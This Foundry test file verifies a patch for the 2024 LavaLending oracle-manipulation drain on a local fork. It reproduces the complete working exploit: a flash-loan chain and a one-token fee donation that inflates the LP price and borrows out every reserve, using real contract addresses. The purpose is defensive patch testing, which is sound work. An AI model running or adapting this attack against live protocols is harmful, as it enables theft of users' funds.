// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the LavaLending (Mar 2024) drain.
//
// The attack inflates the price WrapperOracle reports for the USDC/USDCe LP wrapper
// (USDC_USDC_LP, implementation UniV3Wrapper @ 0xf6b3c1...). The oracle counts the
// wrapper's unclaimed Uniswap V3 fees, and LiquidityProviderBase._limitFees() only capped
// those fees when BOTH tokens exceeded the APR limit. A UniV3 flash on the USDC/USDCe pool
// repaid with a ~26,001 USDC "fee" pays fees in USDC only, so the cap never applied and
// the LP price jumped ~74% inside the attack transaction.
//
// The fix (patch/fix.diff), the two changes in Lava's post-mortem:
//   1. _limitFees() caps each token's fees on its own;
//   2. a second _compound() in the same block collects the pending fees as protocol fees
//      (kept out of balance0/balance1, so skim() sends them to the owner).
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the code the EVM Playground runs in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-03-LavaLending_exp --match-path test/LavaLending_patch.sol -vv

interface IERC20Lp {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IUSDTLp {
    function approve(address _spender, uint256 _value) external;
    function balanceOf(address owner) external view returns (uint256);
    function transfer(address _to, uint256 _value) external;
}

interface IBalancerVaultLp {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

interface IUniPairV3Lp {
    function swap(
        address recipient,
        bool zeroForOne,
        int256 amountSpecified,
        uint160 sqrtPriceLimitX96,
        bytes calldata data
    ) external returns (int256 amount0, int256 amount1);

    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IAaveFlashloanLp {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

interface ILendingPoolLp {
    function borrow(address asset, uint256 amount, uint256 interestRateMode, uint16 referralCode, address onBehalfOf)
        external;

    function deposit(address asset, uint256 amount, address onBehalfOf, uint16 referralCode) external;
}

interface IUniV3WrapperLp {
    function approve(address spender, uint256 value) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function getAssets() external view returns (uint256 amount0, uint256 amount1);
    function getUnclaimedFees() external view returns (uint256 amount0, uint256 amount1);
    function balance0() external view returns (uint256);
    function balance1() external view returns (uint256);
    function deposit(uint256 startingAmount0, uint256 startingAmount1, uint256 minAmount0Added, uint256 minAmount1Added)
        external
        returns (uint128 liquidityMinted, uint256 sharesMinted);
    function transfer(address to, uint256 value) external returns (bool);
    function withdraw(uint256 shares) external returns (uint128 liquidityRemoved, uint256 amount0, uint256 amount1);
}

interface IWrapperOracleLp {
    function latestAnswer() external view returns (int256);
}

IERC20Lp constant USDC = IERC20Lp(0xaf88d065e77c8cC2239327C5EDb3A432268e5831);
IERC20Lp constant USDCe = IERC20Lp(0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
IUSDTLp constant USDT = IUSDTLp(0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9);
IERC20Lp constant WETH = IERC20Lp(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
IERC20Lp constant wstETH = IERC20Lp(0x5979D7b546E38E414F7E9822514be443A4800529);
IERC20Lp constant ausdcUsdcLP = IERC20Lp(0x1e482f0606152890F84dD59617e13EC06581B45a);
IBalancerVaultLp constant BalancerVault = IBalancerVaultLp(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IUniV3WrapperLp constant USDC_USDC_LP = IUniV3WrapperLp(0x10bdA01aC4E644fD84a04Dab01E15A5eDcEE46dD);
IUniPairV3Lp constant WETH_USDC = IUniPairV3Lp(0xC6962004f452bE9203591991D15f6b388e09E8D0);
IUniPairV3Lp constant WETH_USDCe = IUniPairV3Lp(0xC31E54c7a869B9FcBEcc14363CF510d1c41fa443);
IUniPairV3Lp constant USDC_USDCe = IUniPairV3Lp(0x8e295789c9465487074a65b1ae9Ce0351172393f);
IAaveFlashloanLp constant AaveFlashloan = IAaveFlashloanLp(0x794a61358D6845594F94dc1DB02A252b5b4814aD);
ILendingPoolLp constant LendingPool = ILendingPoolLp(0x403049E886b13E42C149f15450CEB795216cddC6);
IWrapperOracleLp constant WRAPPER_ORACLE = IWrapperOracleLp(0x7746872c6892bCfB4254390283719f2Bd2D4Da76);
address constant aUSDC = 0x16Cb622CaE7Ad9fd2b0780b2026ED301414781fE;
address constant aUSDCe = 0x16cba9A6a9BB38e339D4250dA0Afd919c6bDBDfE;
address constant aUSDT = 0x8Da6Bc74B2534030cD38C996C395B914990fa684;
address constant aWETH = 0xec9b99C8262b72d846F0F80fCE76AF7D3c7c6AF6;
address constant awstETH = 0xCB1332663a39f238BCD1cc7621E3E24A50251b94;
// UniV3Wrapper implementation behind the USDC_USDC_LP ERC1967 proxy: the etched contract.
address constant WRAPPER_IMPL = 0xF6b3C18023C1e387A673B3101C73FC985290FBD9;

/// The DeFiHackLabs attack from test/LavaLending_exp.sol (same calls, same constants), moved
/// into its own contract so it can run against both versions. It is the same code as the
/// Playground's synthetic exploit.
contract LavaAttacker {
    uint256 private constant multiplier = 1e12;
    uint256 private constant divisor = 3567;
    uint256 private constant specifiedUSDCAmount = 3_940_702_470_228;
    uint256 private constant specifiedUSDCeAmount = 5_490_000_000_000;
    uint256 private constant amountOfWETHToTransfer = 35_735_259_567_507_709_558;
    uint256 private constant valueForCalcDepositAmount = 6_401_169_117_048;
    uint160 private constant priceLimitForSwap1 = 79_232_123_823_359_799_118_287_999_568;
    uint160 private constant priceLimitForSwap2 = 79_188_560_314_459_151_373_725_315_960;

    Helper private helper;
    Borrower private borrower;

    function run() external {
        uint256 amountWETH = calcWETHAmount();
        address[] memory tokens = new address[](3);
        tokens[0] = address(WETH);
        tokens[1] = address(USDC);
        tokens[2] = address(USDCe);

        uint256[] memory amounts = new uint256[](3);
        amounts[0] = amountWETH;
        amounts[1] = USDC.balanceOf(address(BalancerVault));
        amounts[2] = USDCe.balanceOf(address(BalancerVault));

        BalancerVault.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] calldata, uint256[] calldata amounts, uint256[] calldata, bytes calldata)
        external
    {
        WETH_USDC.flash(address(this), 0, 1, abi.encode(uint256(1), uint8(1)));
        WETH.transfer(address(BalancerVault), amounts[0]);
        USDC.transfer(address(BalancerVault), amounts[1]);
        USDCe.transfer(address(BalancerVault), amounts[2]);
    }

    function uniswapV3FlashCallback(uint256, uint256 fee1, bytes calldata data) external {
        (uint256 borrowedAmount, uint8 flashId) = abi.decode(data, (uint256, uint8));
        if (flashId == 1) {
            uint256 amountUSDC;
            if (USDC.balanceOf(address(this)) < specifiedUSDCAmount) {
                amountUSDC = specifiedUSDCAmount - USDC.balanceOf(address(this));
            } else {
                amountUSDC = 1;
            }
            address[] memory assets = new address[](2);
            assets[0] = address(USDC);
            assets[1] = address(USDCe);
            uint256[] memory flashAmounts = new uint256[](2);
            flashAmounts[0] = amountUSDC;
            flashAmounts[1] = 1;
            uint256[] memory interestRateModes = new uint256[](2);
            AaveFlashloan.flashLoan(address(this), assets, flashAmounts, interestRateModes, address(this), "", 0);
            USDC.transfer(address(WETH_USDC), 2);
        } else if (flashId == 2) {
            USDC.approve(address(USDC_USDC_LP), type(uint256).max);
            USDCe.approve(address(USDC_USDC_LP), type(uint256).max);
            USDC_USDC_LP.deposit(1e9, 1e9, 0, 0);
            helper = new Helper();
            WETH.transfer(address(helper), amountOfWETHToTransfer);
            helper.depositAndBorrow();

            int256 swapAmount = USDCeToUSDC();
            USDC_USDC_LP.withdraw(USDC_USDC_LP.balanceOf(address(this)));

            uint256 amount0 = 2_699_999_999_117;
            uint256 amount1 = 2_700_269_999_117;
            uint256 startingAmount0_1 = amount0 * ((1e18 * valueForCalcDepositAmount) / (amount0 + amount1));
            uint256 startingAmount1_1 = amount1 * ((1e18 * valueForCalcDepositAmount) / (amount0 + amount1));
            USDC_USDC_LP.deposit(startingAmount0_1 / 1e18, startingAmount1_1 / 1e18, 0, 0);
            uint256 startingAmount0_2 = 20 * (startingAmount0_1 / 1e18);
            uint256 startingAmount1_2 = 20 * (startingAmount1_1 / 1e18);
            (, uint256 sharesMinted) = USDC_USDC_LP.deposit(startingAmount0_2 / 1000, startingAmount1_2 / 1000, 0, 0);
            USDC_USDC_LP.approve(address(LendingPool), type(uint256).max);
            WETH.approve(address(LendingPool), type(uint256).max);

            LendingPool.deposit(address(WETH), WETH.balanceOf(address(this)), address(this), 0);
            LendingPool.deposit(
                address(USDC_USDC_LP), USDC_USDC_LP.balanceOf(address(this)) - sharesMinted, address(this), 0
            );

            borrower = new Borrower();
            ausdcUsdcLP.transfer(address(borrower), ausdcUsdcLP.balanceOf(address(this)));
            LendingPool.borrow(address(USDC_USDC_LP), USDC_USDC_LP.balanceOf(address(ausdcUsdcLP)), 2, 0, address(this));
            USDC_USDC_LP.withdraw(USDC_USDC_LP.balanceOf(address(this)));
            // 1 USDC flash repaid with 26,001 USDC: the excess is paid to the pool's in-range LPs as fees.
            USDC_USDCe.flash(address(this), 1_000_000, 0, abi.encode(uint256(1_000_000), uint8(3)));

            borrower.borrow();
            USDCToUSDCe(swapAmount);
            USDCe.transfer(address(WETH_USDCe), borrowedAmount + fee1);
        } else if (flashId == 3) {
            USDC.transfer(address(USDC_USDCe), 26_001_000_000);
        }
    }

    function executeOperation(address[] calldata, uint256[] calldata amounts, uint256[] calldata premiums, address, bytes calldata)
        external
        returns (bool)
    {
        uint256 amountUSDCe = specifiedUSDCeAmount - USDCe.balanceOf(address(this));
        WETH_USDCe.flash(address(this), 0, amountUSDCe, abi.encode(uint256(amountUSDCe), uint8(2)));
        USDC.approve(address(AaveFlashloan), amounts[0] + premiums[0]);
        USDCe.approve(address(AaveFlashloan), amounts[1] + premiums[1]);
        return true;
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        if (amount0Delta > 0) {
            USDC.transfer(address(USDC_USDCe), uint256(amount0Delta));
        } else {
            USDCe.transfer(address(USDC_USDCe), uint256(amount1Delta));
        }
    }

    function calcTokenAmount(uint256 aTokenBal, uint256 amount) private pure returns (uint256 tokenAmount) {
        uint256 multipliedBalance = aTokenBal * multiplier;
        tokenAmount = (amount + (multipliedBalance / divisor));
    }

    function calcUSDCLPAmount() private view returns (uint256 amountUSDC) {
        (uint256 amount0, uint256 amount1) = USDC_USDC_LP.getAssets();
        uint256 scaledSumOfAmounts = ((amount0 + amount1) * multiplier) / divisor;
        amountUSDC = (12_625 * scaledSumOfAmounts) / 10_000;
    }

    function calcWETHAmount() private view returns (uint256 amount) {
        uint256 aUSDCAmount = calcTokenAmount(USDC.balanceOf(aUSDC), 0);
        uint256 aUSDCeAmount = calcTokenAmount(USDCe.balanceOf(aUSDCe), aUSDCAmount);
        uint256 aUSDTAmount = calcTokenAmount(USDT.balanceOf(aUSDT), aUSDCeAmount);
        uint256 aWETHAmount = WETH.balanceOf(aWETH) + aUSDTAmount;

        uint256 a = aWETHAmount + ((wstETH.balanceOf(awstETH) * 1159) / 1000);
        uint256 b = (a + calcUSDCLPAmount()) * 100;
        uint256 c = (b / 496) * 100;
        amount = (c * 104) / 100;
    }

    function USDCeToUSDC() private returns (int256 amount) {
        (amount,) = USDC_USDCe.swap(address(this), false, int256(specifiedUSDCeAmount), uint160(priceLimitForSwap1), "");
    }

    function USDCToUSDCe(int256 amount) private {
        USDC_USDCe.swap(address(this), true, amount, uint160(priceLimitForSwap2), "");
    }
}

contract Helper {
    function depositAndBorrow() external {
        WETH.approve(address(LendingPool), type(uint256).max);
        LendingPool.deposit(address(WETH), WETH.balanceOf(address(this)), address(this), 0);

        uint256 amount = (USDC_USDC_LP.balanceOf(address(ausdcUsdcLP)) * 99) / 100;
        LendingPool.borrow(address(USDC_USDC_LP), amount, 2, 0, address(this));
        USDC_USDC_LP.transfer(msg.sender, amount);
    }
}

contract Borrower {
    function borrow() external {
        address[] memory tokens = new address[](5);
        tokens[0] = address(USDCe);
        tokens[1] = address(USDC);
        tokens[2] = address(USDT);
        tokens[3] = address(WETH);
        tokens[4] = address(wstETH);

        address[] memory aTokens = new address[](5);
        aTokens[0] = aUSDCe;
        aTokens[1] = aUSDC;
        aTokens[2] = aUSDT;
        aTokens[3] = aWETH;
        aTokens[4] = awstETH;

        for (uint256 i; i < tokens.length; ++i) {
            if (tokens[i] == address(USDT)) {
                LendingPool.borrow(tokens[i], IUSDTLp(tokens[i]).balanceOf(aTokens[i]), 2, 0, address(this));
                IUSDTLp(tokens[i]).transfer(msg.sender, IUSDTLp(tokens[i]).balanceOf(address(this)));
            } else {
                uint256 amount = IERC20Lp(tokens[i]).balanceOf(aTokens[i]);
                LendingPool.borrow(tokens[i], amount, 2, 0, address(this));
                IERC20Lp(tokens[i]).transfer(msg.sender, IERC20Lp(tokens[i]).balanceOf(address(this)));
            }
        }
    }
}

/// Pays a fee into the USDC/USDCe pool in USDC only, like the attack's flashId 3 step.
contract FeeDonor {
    function donate(uint256 usdcFee) external {
        USDC_USDCe.flash(address(this), 1_000_000, 0, abi.encode(usdcFee));
    }

    function uniswapV3FlashCallback(uint256, uint256, bytes calldata data) external {
        uint256 usdcFee = abi.decode(data, (uint256));
        USDC.transfer(address(USDC_USDCe), 1_000_000 + usdcFee);
    }
}

/// Swaps USDCe into the USDC/USDCe pool up to the attack's price limit, which moves the pool
/// tick from -1 into the wrapper's [0, 2] range (the attack's skew step).
contract RangeMover {
    function move(uint256 usdceIn) external {
        USDC_USDCe.swap(address(this), false, int256(usdceIn), 79_232_123_823_359_799_118_287_999_568, "");
    }

    function uniswapV3SwapCallback(int256, int256 amount1Delta, bytes calldata) external {
        USDCe.transfer(address(USDC_USDCe), uint256(amount1Delta));
    }
}

contract LavaLendingPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xf6b3c18023c1e387a673b3101c73fc985290fbd9.hex";
    // The test contract's CREATE addresses already hold code in the fork state (the original
    // test hits CreateCollision), so every contract here is deployed with CREATE2.
    bytes32 constant SALT = keccak256("LavaLending patch test");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 195_240_642);
        vm.label(address(USDC_USDC_LP), "USDC_USDC_LP");
        vm.label(WRAPPER_IMPL, "UniV3Wrapper impl");
        vm.label(address(USDC_USDCe), "USDC_USDCe");
        vm.label(address(LendingPool), "LendingPool");
        vm.label(address(WRAPPER_ORACLE), "WrapperOracle");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(WRAPPER_IMPL, code);
    }

    function _reserves() internal view returns (uint256[5] memory r) {
        r[0] = USDCe.balanceOf(aUSDCe);
        r[1] = USDC.balanceOf(aUSDC);
        r[2] = USDT.balanceOf(aUSDT);
        r[3] = WETH.balanceOf(aWETH);
        r[4] = wstETH.balanceOf(awstETH);
    }

    function _logReserves(string memory tag, uint256[5] memory r) internal {
        emit log_string(tag);
        emit log_named_decimal_uint("  USDCe reserve", r[0], 6);
        emit log_named_decimal_uint("  USDC reserve", r[1], 6);
        emit log_named_decimal_uint("  USDT reserve", r[2], 6);
        emit log_named_decimal_uint("  WETH reserve", r[3], 18);
        emit log_named_decimal_uint("  wstETH reserve", r[4], 18);
    }

    function _fund(address to, uint256 usdcAmount, uint256 usdceAmount) internal {
        // Balancer Vault holds millions of both stablecoins at the fork block.
        vm.startPrank(address(BalancerVault));
        USDC.transfer(to, usdcAmount);
        USDCe.transfer(to, usdceAmount);
        vm.stopPrank();
    }

    /// Control: the unpatched wrapper lets the attack drain the lending pool (same attack, same fork block).
    function test_vulnerable_drainsLendingPool() public {
        uint256[5] memory before = _reserves();
        LavaAttacker attacker = new LavaAttacker{salt: SALT}();
        attacker.run();
        uint256[5] memory afterR = _reserves();
        _logReserves("vulnerable: reserves before", before);
        _logReserves("vulnerable: reserves after", afterR);
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDC", USDC.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: attacker USDCe", USDCe.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: attacker USDT", USDT.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: attacker wstETH", wstETH.balanceOf(address(attacker)), 18);
        assertGt(WETH.balanceOf(address(attacker)), 20 ether, "attacker keeps > 20 WETH");
        assertGt(USDT.balanceOf(address(attacker)), 60_000e6, "attacker keeps > 60k USDT");
        for (uint256 i; i < 5; ++i) {
            assertEq(afterR[i], 0, "every reserve is emptied");
        }
    }

    /// Control for the mechanism: on the unpatched wrapper a one-token fee donation inflates the LP price.
    function test_vulnerable_usdcFeeDonationInflatesLpPrice() public {
        (uint256 p0, uint256 p1) = _priceAroundDonation();
        emit log_named_uint("vulnerable: LP price before donation", p0);
        emit log_named_uint("vulnerable: LP price after donation", p1);
        assertGt(p1, p0 + p0 / 100, "price rises by more than 1%");
    }

    /// The patched wrapper: the same attack reverts and the lending pool keeps every reserve.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256[5] memory before = _reserves();
        LavaAttacker attacker = new LavaAttacker{salt: SALT}();
        vm.expectRevert(bytes("11")); // VL_COLLATERAL_CANNOT_COVER_NEW_BORROW
        attacker.run();
        uint256[5] memory afterR = _reserves();
        _logReserves("patched: reserves after the reverted attack", afterR);
        for (uint256 i; i < 5; ++i) {
            assertEq(afterR[i], before[i], "reserve unchanged");
        }
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gets nothing");
    }

    /// The patched wrapper ignores a fee donated in one token within the block: the LP price stays put.
    function test_patched_usdcFeeDonationDoesNotMoveLpPrice() public {
        _applyPatch();
        (uint256 p0, uint256 p1) = _priceAroundDonation();
        emit log_named_uint("patched: LP price before donation", p0);
        emit log_named_uint("patched: LP price after donation", p1);
        assertApproxEqRel(p1, p0, 1e14, "price moves by less than 0.01%");
    }

    /// Honest users can still deposit and withdraw through the patched wrapper.
    function test_patched_depositAndWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        _fund(alice, 10_000e6, 10_000e6);
        uint256 usdcBefore = USDC.balanceOf(alice);
        uint256 usdceBefore = USDCe.balanceOf(alice);

        vm.startPrank(alice);
        USDC.approve(address(USDC_USDC_LP), type(uint256).max);
        USDCe.approve(address(USDC_USDC_LP), type(uint256).max);
        (uint128 liquidity, uint256 shares) = USDC_USDC_LP.deposit(10_000e6, 10_000e6, 0, 0);
        vm.stopPrank();
        assertGt(liquidity, 0, "liquidity minted");
        assertEq(USDC_USDC_LP.balanceOf(alice), shares, "shares minted to alice");
        uint256 spent = (usdcBefore - USDC.balanceOf(alice)) + (usdceBefore - USDCe.balanceOf(alice));
        emit log_named_decimal_uint("alice deposited (USDC + USDCe)", spent, 6);

        // next block: withdraw runs a normal compound first
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 12);
        vm.prank(alice);
        (, uint256 out0, uint256 out1) = USDC_USDC_LP.withdraw(shares);
        emit log_named_decimal_uint("alice withdrew (USDC + USDCe)", out0 + out1, 6);
        assertEq(USDC_USDC_LP.balanceOf(alice), 0, "shares burned");
        assertApproxEqRel(out0 + out1, spent, 1e15, "alice gets her deposit back (within 0.1%)");
    }

    /// Fees paid after the block's first compound go to the protocol, not to the next withdrawer.
    function test_patched_sameBlockFeesGoToProtocol() public {
        _applyPatch();
        _moveIntoRange();
        address alice = makeAddr("alice");
        _fund(alice, 1_000_000e6, 1_000_000e6);
        FeeDonor donor = new FeeDonor{salt: SALT}();
        _fund(address(donor), 30_000e6, 0);

        vm.startPrank(alice);
        USDC.approve(address(USDC_USDC_LP), type(uint256).max);
        USDCe.approve(address(USDC_USDC_LP), type(uint256).max);
        (, uint256 shares) = USDC_USDC_LP.deposit(1_000_000e6, 1_000_000e6, 0, 0); // first compound of this block
        vm.stopPrank();
        uint256 spent = 2_000_000e6 - USDC.balanceOf(alice) - USDCe.balanceOf(alice);

        uint256 accounted0 = USDC_USDC_LP.balance0();
        uint256 held0 = USDC.balanceOf(address(USDC_USDC_LP));
        donor.donate(26_001e6); // fee paid in USDC only, same block

        vm.prank(alice);
        (, uint256 out0, uint256 out1) = USDC_USDC_LP.withdraw(shares); // second compound of this block
        uint256 swept = USDC.balanceOf(address(USDC_USDC_LP)) - USDC_USDC_LP.balance0() - (held0 - accounted0);
        emit log_named_decimal_uint("alice deposited (USDC + USDCe)", spent, 6);
        emit log_named_decimal_uint("alice withdrew (USDC + USDCe)", out0 + out1, 6);
        emit log_named_decimal_uint("USDC fees swept to the protocol (skimmable)", swept, 6);
        // alice gets her deposit back (plus a few micro-USDC of rounding), not the ~16k USDC of donated fees
        assertLt(out0 + out1, spent + 1e6, "the withdrawer does not collect the donated fees");
        assertEq(USDC_USDC_LP.balance0(), accounted0, "swept fees are not credited to shareholders");
        assertGt(swept, 16_000e6, "the wrapper's share of the donation is kept as protocol fees");
    }

    function _moveIntoRange() internal {
        RangeMover mover = new RangeMover{salt: SALT}();
        deal(address(USDCe), address(mover), 5_490_000e6);
        mover.move(5_490_000e6);
    }

    function _priceAroundDonation() internal returns (uint256 p0, uint256 p1) {
        _moveIntoRange();
        FeeDonor donor = new FeeDonor{salt: SALT}();
        _fund(address(donor), 30_000e6, 0);
        // as in the attack, a small deposit runs the block's first compound before the donation
        address bob = makeAddr("bob");
        _fund(bob, 1_000e6, 1_000e6);
        vm.startPrank(bob);
        USDC.approve(address(USDC_USDC_LP), type(uint256).max);
        USDCe.approve(address(USDC_USDC_LP), type(uint256).max);
        USDC_USDC_LP.deposit(1_000e6, 1_000e6, 0, 0);
        vm.stopPrank();
        p0 = uint256(WRAPPER_ORACLE.latestAnswer());
        donor.donate(26_001e6);
        p1 = uint256(WRAPPER_ORACLE.latestAnswer());
    }
}
